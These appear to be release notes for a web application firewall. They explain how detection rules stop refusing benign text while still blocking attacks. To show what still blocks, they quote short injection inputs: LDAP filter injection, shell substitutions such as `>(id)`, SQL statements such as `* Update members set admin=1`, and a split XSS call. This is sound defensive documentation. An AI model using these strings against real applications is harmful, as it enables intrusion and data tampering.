- **Tests and documentation.** Integration tests cover the endpoint breakdown, reason classification, source filter, Observe exclusion, long and markup-like values, sums and unknowns. The browser fixture covers the open-row layout at 1440, 1024, 820 and 390 px in both themes, every headline, LAN and shared-private advice, the newest-five list and update stability. The dashboard and management API documentation and Live traffic flow screenshots are updated.

#### Live traffic flow shows sources, status rows and request-weighted lines (#520)

- **Live traffic flow.** The Live traffic map's flow panel is now **Live traffic flow**: a summary strip (requests and blocked per minute, applications to check, last update), controls for Moving dots, Hide LAN traffic, Show all and Pause updates, Internet above and LAN left of Aegis, a red line for blocked requests to a stop sign, and applications as rows with status, 30-minute trend, allowed and blocked counts. One row opens at a time with a larger trend, a dashed usual line and the application link; its path is spotlighted while Normal rows step back. Opening a row still filters the map and log; search and pages appear for long lists.
- **Blocked-activity status decided on the server.** `GET /api/live-traffic` events carry `source_network` (`lan` or `internet`); per-application last-minute totals in `application_totals`; and `application_status` with the status (Under attack, Above usual, Blocked from LAN, Normal, Disabled), the usual value (median blocked internet requests per minute over 24 hours without the last 30 minutes) and 30 minutes of blocked requests per minute. Blocked internet requests are compared with what is usual: at least 20 and more than 6 times usual is Under attack, at least 10 and more than 2 times usual is Above usual, any LAN block is Blocked from LAN unless one shared private address suggests a proxy, and a status improves only after 15 seconds in the browser.
- **Minute totals.** A new additive `access_minute_totals` table (schema version 47) keeps allowed and blocked counts per minute, application and source for 7 days. One replica fills complete minutes from the durable access log behind an advisory lock; each application's minutes run from its first recorded activity, a minute without requests is stored as zeroes, the primary key prevents double counting, and minutes missed up to six hours back are filled in. Each second reads the last minute from the log and the rest from that table; the last-minute totals are computed at most once per second and dashboards refreshing within that second share the one result. The usual value counts history per application, so a newly created application reads "not known yet" until it has an hour of its own.
- **Hide LAN traffic.** The stored Hide local traffic preference now means LAN everywhere and was renamed: it uses the panel's LAN classification (private, loopback or link-local after trusted proxies, or Local network marked), so LAN no longer shows unmarked private addresses while hidden. On the Live traffic page the one switch covers the panel, map and log.
- **Shared private client hint.** When every sampled request shares one private address, the panel links to the trusted-proxy help and does not flag Blocked from LAN.

#### Job advertisements that mention working time and a free perk are no longer refused as shell commands (#500)


- **Job advertisements pass by default.** CRS rules 932230 and 932250 read the word `time` in a job advertisement as a Unix command prefix, so sentences such as `Full time or part time, 5-day week, no split shifts. We offer: fair pay, free meals, a team that laughs.` were refused as shell commands. Prose confirmation now runs the same sentence check for 932230 and 932250 as for 932235, replacing ordinary sentence words before each rule's own pattern is checked again.
- **Shell commands still block.** Where a command name can follow `time` in any position or spelling the rules read, or command syntax stands before it, the word keeps its weight, alone and beside an advertisement sentence; options, paths, separators, line breaks and command names after an ordinary sentence word keep theirs as before, as do every existing held-out attack and every GoTestWAF attack.
- **Evidence.** The hits stay in the rule IDs and the waived rule IDs are listed in `prose_waived_rule_ids` with the `prose_unconfirmed` signal.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, also for existing policies. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### API gateway route path patterns are no longer refused as LDAP filters or shell expressions (#499)


- **Route path patterns in configuration fields pass by default.** API gateway, proxy and redirect settings hold a path pattern such as `^/v[12]/orders(/.*)?$`. Detection pack rule 600010 reads the bracketed group as an LDAP filter and CRS rule 932130 reads the character class behind a slash as a shell expression, so the request was refused at the default threshold. Prose confirmation now leaves the weight of those two rules out when every value of the argument is a route path pattern, or holds none of the signs of either rule, and at least one is a pattern of at most 4 KiB: it begins with `/` or `^/`, holds another path separator, and uses only path characters, character classes, groups with non-empty alternatives and quantifiers, with `^` only at the start, `$` only at the end and groups nested at most eight deep.
- **Attacks still block.** LDAP filters such as `(&(objectClass=person)(uid=*))`, shell expressions such as `>(id)`, `$(...)` and `/v[12]` outside a path-pattern shape, a pattern with a quote, semicolon, backslash, percent sign or comment marker (`#`, `/*`, `//`, `--`), and any attack beside a pattern count as before. Values over the size bound, groups over the depth bound and malformed classes, groups, alternatives or counts fail closed.
- **Evidence.** The hits stay in the rule IDs and 600010 and 932130 are listed in `prose_waived_rule_ids` when their weight was left out.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Java exceptions in crash reports are no longer refused as Java attacks (#492)


- **Crash reports pass by default.** CRS rule 944130 looks for the class names in its `java-classes.data` list anywhere in an argument, and that list names common Java types and exception classes, so a crash report such as `java.lang.NullPointerException: Attempt to invoke virtual method 'int java.lang.String.length()' on a null object reference` was refused. Prose confirmation now leaves the weight of 944130 out when every value of the query argument, form field, JSON body field, form or text body is a Java exception line with its message, optionally followed by `Caused by` or `Suppressed` lines and stack frames, and every listed class name sits where a crash report carries one: in the exception class of the exception line or a `Caused by` or `Suppressed` line, where the listed name is the class itself, ends a real exception class name or is followed inside the class by more than an exception suffix; in the class of a stack frame whose source location names that class; or in the message as one of the common value types `java.lang.String`, `java.lang.Integer`, `java.lang.Object`, `java.lang.Class`, `java.lang.Number` and `java.lang.Enum`, bare and not followed by a call, a member access or a bracket. Only in the message of a `NullPointerException` may such a common value type carry one member and an empty argument list, in quotes and after `invoke`. In a `ClassCastException` message the JVM's parenthesized module and loader explanation is accepted in its fixed forms, with the two cast classes only at the fixed class places. Other fields of a crash-report form body may carry ordinary metadata text with no listed class name, no code, no control character and no execution token.
- **Java attacks and code keep their weight.** A name that ends in `Exception`, `Error` or `Throwable` explains nothing by that suffix: a listed class name with such a suffix keeps its weight everywhere, except where the whole class is a real Java exception class of its own. A listed class name used as a payload, one that is not a common type in the message, one in a member chain that names a listed class, one inside a frame that is not a real source location, and one in a serialized object stream always count. A message that holds code refuses the report for the whole value. The check is by structure rather than by words: a method call or invocation chain, a constructor call, an assignment, a string joined by `+`, an import statement, an expression or template opener or its closed form, a class literal, a method reference, a null-safe or non-null member access, `!!` before a type, `@type` as a key, a member access on a quoted literal, a member chain ending in `getClass`, `class`, `forName` or `valueOf`, and a URL scheme beside a class name all refuse it. Spacing that Java and the expression languages allow around `(`, `[` and `.`, after `new` and `T`, does not change the comparison, and full-width forms, the HTML entity forms of the dollar sign and invisible characters inside an opener are compared as the characters they stand for. A value naming `Runtime`, `getRuntime`, `exec` or `ProcessBuilder`, an attack class in another field of the same form or body, and any value that is not explained keep the weight for the request.
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids`.
- **Measurement.** The new `java-exceptions` held-out set records 14/14 attacks blocked and 9/11 benign crash reports blocked before the change, and 14/14 attacks blocked and 0/11 benign blocked after it; no attack is lost on any held-out set. The default policy blocks 672/675 GoTestWAF attacks and 7/141 GoTestWAF benign probes, both unchanged, and blocks 47/747 legitimate-corpus requests with no request blocked by 944130; the crash-report request `err-007` is now allowed.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Short list items that begin with a verb are no longer refused as SQL statements (#490)


- **Short release-note and task list items pass by default.** Release notes, changelogs and task lists begin items with an ordinary verb and its object, such as `* Update translations`, `* Create account`, `* Load more items` or `* Drop off the keys at 9`. Rule 942360 read the verb behind the list marker as the start of an SQL statement and refused the request. The structured-text confirmation now leaves its weight out when every verb the rule finds is Create, Drop, Load, Update or Insert, stands directly behind a bullet list marker (`-`, `*` or `+`) at the start of its line and has a word behind it on the same line. That rests on one property, which needs no complete word list: a bullet is an operator that needs an operand; Create, Drop, Load, Update and Insert are reserved words in SQL Server, so none of them can be that operand and the batch does not parse; and the other supported databases need a semicolon between two statements, which a value of this check never holds. Further checks are a second line of defence, not a complete list: a line that ends after the verb never qualifies; Create, Drop and Load are followed by a word that is no object keyword of those statements in the grammars of the supported databases (`table`, `index`, `user`, `data`, `certificate`, `assembly`, `unlogged`, `virtual`, `blockchain`, `immutable`, `sharded`, `duplicated` and their like); Update and Insert are followed by a word with no SQL word behind it on the same line that could continue the statement (`SET`, `VALUES`, `SELECT`, `INTO`); no word behind the verb or further on its line is one of the statement words the lists name (`EXEC`, `SHUTDOWN`, `CREATE TABLE` and their like, with a keyword-follower rule so `* Create backup copy` and `* Create release notes` stay items); and every following line must begin with a bullet list marker, so no statement can follow the item on a line of its own. A numbered marker never qualifies, and only ASCII letters, digits and ordinary punctuation are accepted. The check uses the shared statement decision that refuses statements behind a number or a list marker (#518), and a value as a whole, a bullet item inside it included, is not valid SQL in any supported database.
- **Items that begin with Rename keep their weight (known limit).** Rename is not a reserved word in SQL Server and can be read as a column name, so it is not a confirmed verb; `* Rename draft folder` and `* Rename table a to b` stay refused.
- **What still blocks.** Statements and statement fragments of the same shape keep their weight, with or without a list marker in front of them: `* Update members set admin=1`, `* Insert members values (1)`, `* Insert into members values (1)`, `* Create table x (a int)`, `* Create user kim`, `* Drop table members`, `* Load data infile 'x' into table t`, `* Rename table a to b`, `* Delete from members`, `* Select 1`, `* Create blockchain table t1 (a int)`, a verb with a quote, a semicolon, a comment or a control character, a statement on a following line that starts with no bullet marker, and a statement behind a marker or a number on a line before the item. A statement at the very start of a line before the item is not read by rule 942360 with or without the item below it, and the item does not remove the weight any other rule gives it. Every other rule still counts on these values.
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids` with the `prose_unconfirmed` signal, under the existing `managed_signatures.prose_confirmation_structured` setting (`on` by default; `off` in any stacked policy applies).
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.prose_confirmation_structured` to `off` to restore the previous behavior; this also turns off the confirmations for lists, tasks and Boolean searches.

#### Well-known-text geometry literals are no longer refused as SQL function calls (#485)


- **Geometry literals pass by default.** Rule 942151 (SQL function names) read `POLYGON((9.98 53.55, ...))`, `LINESTRING(...)`, `MULTIPOINT(...)`, `GEOMETRYCOLLECTION(...)` and the other well-known-text types as calls to SQL functions, so map and geometry imports were refused. The weight of the rule on an argument is no longer counted when every value is one geometry literal of the seven well-known-text types: an optional dimension marker, `EMPTY`, or coordinate numbers, commas and parentheses in the shape its type requires, and only a geometry collection may hold nested literals, up to depth 8.
- **SQL still blocks.** A geometry name in any other position, a call whose parentheses hold anything but coordinate numbers, a subquery, a quote, a comment, an escape, a semicolon, extra text and a second geometry count as before, alone and beside such a literal. Coordinates must be decimal numbers, 2 to 4 per point, with no letter or operator between them.
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation. To keep refusing geometry literals in one application only, use a separate policy there.

#### Function calls in automation expressions are no longer refused as SQL (#484)


- **Ordinary function-call expressions pass by default.** libinjection (942100) reads every function call as SQL, and rule 942151 reads the names of the functions that are also SQL functions, so automation expressions such as `trim(message)`, `lower(email)` or `concat(name, ' <', email, '>')` were refused. The weight of those two rules on an argument is no longer counted when every value is one call, or one comparison between a call and a number such as `length(message) > 20`, made only of a fixed list of pure text functions, plain identifiers, numbers and short single-quoted texts whose content holds no quote, backslash, escape, comment, semicolon, parenthesis or SQL keyword.
- **SQL still blocks.** Unknown functions, functions with an effect on the session or server such as `sleep`, `benchmark` and `load_file`, subqueries, quoted SQL, comments, escapes, comparisons to fields or texts, boolean operators, a second expression and anything else beside the call count as before. A value that cannot be told apart from a SQL expression stays refused.
- **Evidence.** The hits stay in the rule IDs and are listed in `prose_waived_rule_ids`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation. To keep refusing function-call expressions in one application only, use a separate policy there.

#### Texts with a percentage in front of a bracket are no longer refused as SQL (#483)


- **Percentages with a remark in brackets pass by default.** libinjection (942100) read a number, a percent sign and a bracket as a remainder expression, so reports, slides and dashboards with lines such as `Revenue +12% (vs. Q1 2025)` were refused. The weight of the rule on an argument is no longer counted when every value is ordinary text in which each bracket stands behind a number and a percent sign and holds a remark of at least two ASCII words, numbers and sentence punctuation only.
- **SQL still blocks.** Quotes, comparisons, comments, escapes, semicolons, backslashes, variables, commas inside a remark, nested brackets, the operator signs `&`, `/`, `:`, `?` and `!`, a one-word remark such as `VAT 19% (Germany)` and any SQL word that can begin a statement, act as an operator or continue a statement as a clause, such as `select`, `sleep`, `like`, `in`, `is`, `order`, `by` or `limit`, count as before, alone and beside such a text. A remark that cannot be told apart from a SQL expression stays refused.
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation. To keep refusing percentages in one application only, use a separate policy there.

#### Applications show real protection status and new applications start in Observe (#481)

- **One server-computed protection state per application.** Applications, the dashboard, `GET /api/sites` and MCP `list_applications`/`get_dashboard` now show Protected, Watching, Partly protected, Not protected or Off with a short reason and per-scope addresses, level and contributing policies. The server uses the gateway's existing policy selection, stacking and client-address composition, so status and enforcement cannot drift; a policy that cannot load or evaluate lowers the state with a reason and never reports Protected. Local rate limits and bot checks alone do not count as inspection, and a top-level Block policy with signatures in Observe reports Watching. Totals are real links filtered through the URL and scoped callers only see and count applications they may read.
- **New applications default to Observe.** Application creation assigns the built-in Baseline protection (Observe) policy atomically when `initial_policy_id` is omitted, uses an explicit positive policy id when given, and treats `0` as no policy. Failed assignment creation is rolled back. Existing applications keep their exact policies on upgrade, and the new built-in is added unassigned; a backup/restore drill verifies assignments and local protection settings survive.
- **Consistent status component and one-click fixes.** The shared badge always shows icon, text and colour with light/dark and forced-colour support and a steady Not-protected glow. Eligible administrators can start watching on uninspected scopes or start blocking after a short confirmation; shared observe policies are moved via a matching blocking policy or explained instead of being silently changed. Users without policy permission see no fix action. Certificate and upstream problems remain separate badges.
- **Layout and wording follow the task.** Protection totals stay in one left-aligned row that wraps when space is short, and at 700 px and narrower each application appears as a card with its name, protection state with reason and fix action, routing and certificate badges and actions without sideways scrolling. The dashboard protection panel sits directly below the top figures, lists up to eight applications needing work first and links to all applications, while its totals always count every application in the caller's scope. Enabled unprotected applications are counted under Need attention and named first in the Attention column; the Start blocking confirmation names scoped clients or every client, and the Off state uses a power icon.
- **Upgrade note.** Update every replica before relying on the new API fields or one-click fixes. The new built-in Observe baseline is left unassigned for existing installations; no existing application is reassigned. See [applications](docs/applications.md#understand-protection) and [updating](docs/updating.md#application-protection-status-and-observe-defaults).

#### the Traffic page carries the Traffic name and no Rules tabs (#462)


- **The Traffic page no longer renders the Rules workspace tabs.** Signatures, Rule feeds and Signature sets were shown with Signatures marked as current although none of them was the open page; the three Rules pages keep their tabs. A new browser fixture suite (`tests/traffic-page-ui.cjs`, CI suite `traffic-page`) covers both the missing tabs on Traffic and the Rules pages keeping theirs.
- **Sidebar, breadcrumb, heading and page title now all say "Traffic".** The heading read "Traffic evidence" while the rest of the shell said "Traffic". The evidence table keeps its descriptive region label.

#### Texts such as "Please confirm (by phone or mail)" are no longer refused as cross-site scripting (#459)


- **Words that are also names of JavaScript functions pass by default in front of a remark in parentheses.** CRS 941390 reads confirm, import, alert, prompt or fetch followed by a parenthesis as a call. Its weight on an argument is now left out when every such hit would be a syntax error in a script: two words stand directly behind each other at the beginning of the parentheses, or a plain word stands directly in front of the name or behind the parentheses.
- **Calls still block**, with or without a space in front of the parenthesis, also beside such a text. The other names of the rule, such as `eval` and `setTimeout`, always count. A text that is also a valid call, such as `Import (optional)` on its own, can still be refused.
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids`.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.prose_confirmation_structured` to `off` to restore the previous behavior; this also turns off the checks for lists, tasks and Boolean searches.

#### Texts such as "The new user (Kim) cannot sign in." are no longer refused as SQL (#452)


- **Words that are also names of SQL functions pass by default in front of a remark in parentheses.** Words such as user, database, schema, quote, interval or timestamp followed by a parenthesis look like a function call to CRS 942140, 942151 and 942190, and to libinjection (942100) in some texts. The weight of a rule is now left out when SQL could not call the function there, because the parentheses hold plain words without a comma or operator between them, or because a plain word stands in front of the name, and when the rule finds nothing else in the value.
- **SQL function calls still block**, with or without a space in front of the parenthesis, also beside such a text. A text that is also a valid call, such as `Database (backup)` on its own, can still be refused.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. The hits stay in the rule IDs, and the rules are listed in `prose_waived_rule_ids`. Set `managed_signatures.prose_confirmation_structured` to `off` to restore the previous behavior; this also turns off the checks for lists, tasks and Boolean searches.

#### Sentences such as "The date is wrong; update it." are no longer refused as SQL (#445)


- **Verbs behind a semicolon pass by default when they are part of a sentence.** CRS rule 942350 reads a semicolon and a verb such as `update`, `delete` or `select` as a second SQL statement, and 932370 reads `update` there as a Windows program. The weight of 942350 is now left out when no verb in such a place can begin a statement: a word such as `the` or `another` with a further word follows, a pronoun such as `it` that ends the sentence or goes on with ordinary words, or a second verb as in `update or drop it`.
- **Statements still block.** Each verb is judged on its own. A verb with its object directly behind it (`; delete members`), an alias (`; delete it from members it`), comments and encoded characters count as before.
- **Evidence.** The hits stay in the rule IDs and are listed in `prose_waived_rule_ids`.
- **Upgrade note.** Both are on by default for every policy with managed signatures, including existing ones. The check for 942350 is part of `managed_signatures.prose_confirmation_structured`, the one for 932370 of `managed_signatures.prose_confirmation`. Setting `prose_confirmation` to `off` restores the previous behavior for both.

#### Formulas in LaTeX notation such as $(a+b)^2$ are no longer refused as code (#434)


- **Common formulas pass by default.** CRS rules 932130, 932280 and 933180 read `$(a+b)^2$`, the index in `$m_{i,j}$` and `$f(x) = 3x - 2$` as shell expressions or PHP calls. Prose confirmation now takes such formulas out of an argument of at most 8 KiB, and leaves the weight of a rule out when the rule finds nothing else there.
- **Code still blocks.** Commands, paths and variables in brackets or braces, a command behind a formula, PHP calls that PHP can parse, and everything beside a formula count as before. A few formulas stay refused, for example those with words in the brackets, or `$(R + 1)$`, because R is a program.
- **Evidence.** The hits stay in the rule IDs and are listed in `prose_waived_rule_ids`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Calculations such as (250-25)*1.19 or sqrt(16) are no longer refused as SQL (#432)


- **Calculations and function definitions pass by default.** libinjection (942100) and the CRS rules 942151 and 933160 read brackets and mathematical functions as SQL or PHP. Their weight on an argument is no longer counted when each of its values is one calculation: numbers, variables of one letter, arithmetic signs, brackets and a fixed list of functions, for example `sqrt(3^2+4^2)`, `sin(30°) = 0.5` or `f(x) = 2*sin(x) + 1`.
- **SQL still blocks.** Other names, texts, subqueries, comments and functions such as `sleep` count as before, and so does everything before or behind a calculation. A comparison of plain numbers such as `log(1000) = 3` is still refused, because `abs(1)=1` is a condition that is always true.
- **Evidence.** The hits stay in the rule IDs and are listed in `prose_waived_rule_ids`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default for every policy with managed signatures, including existing ones. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation. To keep refusing calculations in one application only, use a separate policy there.

#### Tasks and steps such as "- Create an account" are no longer refused as SQL (#429)


- **To-do lists, steps and notes pass by default.** CRS rule 942360 reads Create, Select, Update, Delete, Insert, Load, Rename or Drop behind a list marker, a number, a symbol or an empty line as the beginning of an SQL statement. Its weight on an argument is no longer counted when every such verb is followed by a word such as "a", "the", "your" or "new" and then by words that cannot be the rest of a statement.
- **SQL statements still block.** That includes statements that use such a word as an alias (`delete a from members a`), statements beside a task, and every text above 4 KiB. All other rules count as before. Tasks without such a word, for example `- Update dependencies`, can still be refused.
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids`.
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.prose_confirmation_structured` to `off` to restore the previous behavior; this also turns off the checks for lists and Boolean searches.

#### HTML with a parenthesis behind a tag is no longer refused as a shell command (#424)


- **Remarks such as `<p>(from 9 am)</p>` and `<b>Note:</b> (see below)` pass by default.** CRS 932130 looks for shell process substitution such as `>(command)` and matched every angle bracket in front of a parenthesis. Prose confirmation now leaves its weight out when the parentheses hold plain words that a shell could not run.
- **Commands still block**, with or without a tag, also beside or inside such a remark, and so do the rule's other forms: `$(...)`, `${...}`, `$[...]` and `/name[...]`. A tag in front of a single lower-case word, such as `<li>(vegan)`, can still be refused, because a shell would run a program of that name. So can a single word or number behind a word and a tag, such as `Tables<br>(12)`, because script split by tags, such as `alert<x>(1)`, has the same form.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, also for existing policies. The hit stays in the rule IDs, and 932130 is listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Footnotes, formulas and regular expressions are no longer refused as LDAP filters (#415)


- **Ordinary parentheses pass by default.** The detection pack's rule 600010 matched `*)`, `)(`, `(|` and `(&` anywhere, so `Fields with a star (*) are required`, `(a+b)(a-b)`, `(&euro; 12)` and the redirect rule `^/archive/(.*)$` were refused. Prose confirmation now leaves its weight out when all parentheses balance, no filter item such as `(uid=…)` is there, and each of these signs belongs to a footnote, emphasis, a formula, an HTML entity or a regular expression.
- **Injected filters still block**, also beside such a text. So does code that calls the result of an expression, such as `(name)(1)`, and a star attached to a name, such as `COUNT(*)`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, also for existing policies with the detection pack. The hit stays in the rule IDs, and 600010 is listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### The management API contract is served from its area files (#404)

- **No more generated twins.** `docs/management-api.md` and `internal/app/agent_management_contract.md` — two byte-identical generated copies that changed in 50 and 48 of the last 115 commits and conflicted on every API change — are gone. The Go binary embeds the area files under `docs/management-api/` directly and concatenates them at startup for the `get_management_contract` MCP tool, so the area files are the single source of truth with nothing to regenerate; `make management-api-check` and CI now prove the served contract equals the area files on disk.
- **The hotspot area file is split.** `03-address-objects-geo-agents.md` — which held three unrelated areas and changed in 19 of those commits — is now six focused area files (address objects, geolocation and location dashboards, agent access and keys, managed signatures, agent scopes, dashboards and live traffic), with the rest renumbered to keep the contract order.

#### Policy editor form is split into feature section modules (#403)


- **Policy editor sections are now separate modules.** Each policy feature (basics, access, community, managed signatures, API settings, presets, inspection, exceptions, tuning, flood, endpoint rates, deception, bot, connection limits, client risk, rule groups and application assignments) owns its markup, mount and form reader in `web/src/policy-sections/`, while `web/src/policy-page.ts` only lists the sections in order. The rendered policy form is unchanged, so adding a policy feature adds a module instead of editing one shared template line.

#### rule and detection PRs stop rebuilding the release artifacts (#402)


- **`build-rule-feed.py --check` gains a sources mode.** `--check --sources` validates every rule source and that the artifacts would build — reporting the release a rebuild would produce — without requiring the committed package and descriptor to be fresh. It is the CI mode for PRs that change rule sources without the artifacts.
- **`check-rule-revisions.py` gains `--pr`.** On source-only PRs the release-revision requirement is deferred to the community feed rebuild after merge; per-rule stable-ID and revision discipline is unchanged. PRs that do touch the descriptor, pushes to main and releases keep the full requirement.
- **Community rule validation picks the mode per PR.** PRs and merge groups that do not touch `release.json` or `community-rules.zip` are checked in sources mode; pushes to main, releases and artifact-touching PRs (including the rebuild PR) run the full freshness check, so a stale artifact can never ship.
- **Rule and detection PRs no longer conflict on the artifacts.** Each carries only its source files and tests; after merges the community feed rebuild PR regenerates both artifacts from main. `tests/rule-revisions.py` pins the contract: a source-only change passes sources mode and fails the full check, and regeneration passes both.

#### Regular expressions with counts such as {6,20} are no longer refused (#397)


- **Validation rules, redirect rules and JSON Schema pass by default.** CRS 932280 looks for shell brace expansion such as `{cat,file}` and matched the count in patterns such as `^[a-z0-9_-]{3,16}$`. Prose confirmation now leaves its weight out when every match in the argument is a count of numbers behind an element of a regular expression.
- **Commands still block.** Braces with words, options, paths or empty pieces count as before, also beside or around such a count, and so do numbers in braces attached to a program, address or file name.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, also for existing policies. The hit stays in the rule IDs and is listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Sentences such as "parts & service in Exampleton" are no longer refused (#392)


- **More everyday sentences pass by default.** CRS 932235 also reads lower-case words behind `;` or `&` as commands, so "Sales & service for bikes", "Cut & paste the text" and "We tried twice; make sure the door is open" were refused. Prose confirmation now sets such a word aside when a shell could do nothing with it: a word such as "the" or "sure" follows one of eleven listed commands, or a comma or another sign stands directly behind the word. "Last time", "second time" and similar phrases are recognised as well.
- **Commands still block.** The rest of the clause must be plain words. Options, paths, file names, quotes, variables, assignments, pipes and redirections count as before, and so does any command in front of or behind the clause. Words such as find, head, tail, install and mail still count behind these signs, because their commands could still read, copy or send something.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, with the same evidence as #334. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Spreadsheet formulas such as =IF(C2>1000,"check","ok") are no longer refused (#382)


- **Formulas pass by default.** CRS rules 942230 and 942151 read `IF(` with a comparison and function names such as `MID(` as SQL. Prose confirmation now reads a value that begins with `=` as a spreadsheet formula. The weight of the two rules is left out when the whole value is one formula of known functions, cells, numbers, short texts and operators.
- **SQL still blocks.** Subqueries, column names, variables, comments, escapes, unknown functions and texts with SQL words count as before, and so does everything before or behind a formula. All other rules, libinjection among them, count on formulas too.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default. The hit stays in the evidence, and the rules are listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Texts that mention a file such as package.json are no longer refused (#371)


- **File names in a text pass by default.** CRS rule 930120 looks for the names of well-known files anywhere in an argument, so `package.json is missing` or `Please edit config.yml` was refused. Prose confirmation now sets aside file names that stand as words in a text and searches the rule's own list again in the rest.
- **File access still blocks.** Values that are only a file name or a path, absolute paths, parent directories, URLs, backslashes and escapes count as before. So do names behind an option, a redirect, a program or statement that reads files, or an unknown word at the start of a line or behind `;`, `|` or `&`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default. The hit stays in the evidence, and 930120 is listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation. An application that opens a file named by a whole sentence, or runs a field as a command, should keep the option off or validate that field.

#### Lines that begin with San Francisco, Microsoft or Update are no longer refused (#364)


- **Ordinary words are no longer taken for Windows commands.** CRS rules 932125, 932370 and 932380 look for the names of Windows programs and PowerShell aliases after a line break and ignore case, so an address with the line `San Francisco`, a heading such as `II. Results` or a message with `Update: the meeting moved` was refused. Their weight on a request argument of at most 16 KiB is no longer counted when the rule matches only listed words that begin a line and go on as a sentence.
- **Commands still count.** Windows ignores case, so words that are also programs, such as Print, Replace or Excel, are set aside only on lines without options, paths, file names, addresses, variables and brackets. Del, MD, CD, Reg, Control and all other names always count, and so does everything behind `;`, `&` or `|`.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default. The rules stay in the evidence and are listed in `prose_waived_rule_ids`. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Replies that quote the headers of the earlier mail are no longer refused (#355)


- **Quoted mails pass by default.** Detection pack rule 600020 looks for mail headers at the start of a line, so a reply or note that quotes `From:`, `To:` and `Subject:` of an earlier mail was refused. A mail header section ends at its first empty line. Prose confirmation therefore sets aside `From`, `To`, `CC`, `Subject` and `Reply-To` lines that stand below some text and an empty line, and runs the rule's own pattern again on the rest.
- **Injected headers still block.** Header lines without text and an empty line above them, `BCC` and MIME headers, SMTP and IMAP commands, encoded line breaks, and values that mix kinds of line breaks count as before. So does a value that begins with the quoted headers.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default. The hit stays in the evidence, and 600020 is listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Editor HTML with &amp; or &nbsp; before ordinary words is no longer refused (#352)


- **"Sales & Service" and its HTML form pass by default.** CRS 932235 reads `&` and `;` as the start of a command, so text such as `<p>Sales &amp; service</p>` or `caf&eacute; mail` was refused. Prose confirmation now sets aside a capitalised ordinary word behind an ampersand or entity, and a lower-case one behind an entity when only plain words stand between it and the closing tag of a common text element. The rule's own pattern runs again on the rest.
- **Commands still block.** Options, paths, quotes, comments, separators, substitutions and line breaks before the closing tag count as before, and so do lower-case words outside of such an element. A word also still counts when another entity follows it in the same sentence.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, with the same evidence as #334. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Links with type=file and tags with class="column" are no longer refused (#338)


- **Pasted links and editor markup pass by default.** CRS 932235 also looks for Unix command names after `=`, so campaign links with `utm_source=post`, list links with `type=file` and tags with `class="column"` or `alt="mail"` were refused. Prose confirmation now sets aside plain parameter values in `http` and `https` links and plain attribute values in the tags that markup confirmation allows, and runs the rule's own pattern again on the rest.
- **Commands still block.** Separators, paths and substitutions inside a link or tag, text around them, other tags, and options that take a program (`--exec=bash`) count as before.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, with the same evidence as #334. Setting it to `off` restores the previous behavior, together with the rest of prose confirmation.

#### Lines that begin with Find, Look or Install are no longer refused (#334)


- **Ordinary messages pass by default.** CRS 932235 looks for some 500 Unix command names after a line break and ignores case, so a message was refused when one of its lines began with "Look at the numbers" or "Install the shelf". It also read the word "time" in a sentence as a command. Prose confirmation now sets such words aside and runs the rule's own pattern again; the weight is left out only when nothing else matches.
- **Commands still block.** Only capitalized ordinary words at the start of a line are set aside, and only when the line goes on as a sentence, without options, paths, wildcards, variables, pipes or redirections. Commands in lower case, after a separator or beside such sentences count as before.
